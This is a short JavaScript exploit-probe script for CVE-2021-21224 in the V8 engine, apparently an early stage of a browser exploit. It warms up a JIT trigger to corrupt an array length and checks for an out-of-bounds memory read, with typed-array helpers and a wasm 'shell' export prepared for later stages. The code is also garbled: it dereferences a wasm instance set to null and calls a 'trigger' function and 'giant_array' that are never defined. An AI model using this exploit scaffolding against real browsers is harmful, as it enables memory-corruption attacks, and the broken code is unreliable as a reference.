// CVE-2021-21224 trigger probe (rajvardhan agarwal, BSD-2). Arch-independent first stage:
// does the OOB array-length primitive fire on V8 9.0 / aarch64 at all?
var print = (typeof print === 'function') ? print : console.log;
if (typeof console === 'undefined') { var console = { log: function(){} }; }
var buf = new ArrayBuffer(8);
var f64_buf = new Float64Array(buf);
var u64_buf = new Uint32Array(buf);

var arraybuf = new ArrayBuffer(0x13373);
var wasm_instance = null;

var shell = wasm_instance.exports.shell;
var obj_array = [1337331,1337332,1337333,1337334,wasm_instance,wasm_instance,1337336,1337337];


var t0 = Date.now();
for (let i = 0; i < 30000; ++i) { trigger(giant_array); }
var pair = trigger(giant_array);
var corruptLen = pair[0].length;
var corruptTarget = pair[0];
var oob = "no";
try { var probe = corruptTarget[0x100000 / 8 + 9]; if (typeof probe === 'number') oob = "yes"; } catch (e) { oob = "throw:" + e.name; }
print('p21224 giant=' + giant_array.length + ' corrupt_len=' + corruptLen + ' oob_read=' + oob + ' ms=' + (Date.now() - t0));
print('p21224 RESULT ' + (corruptLen > 100 ? 'LEN-CORRUPT' : 'no-corrupt'));
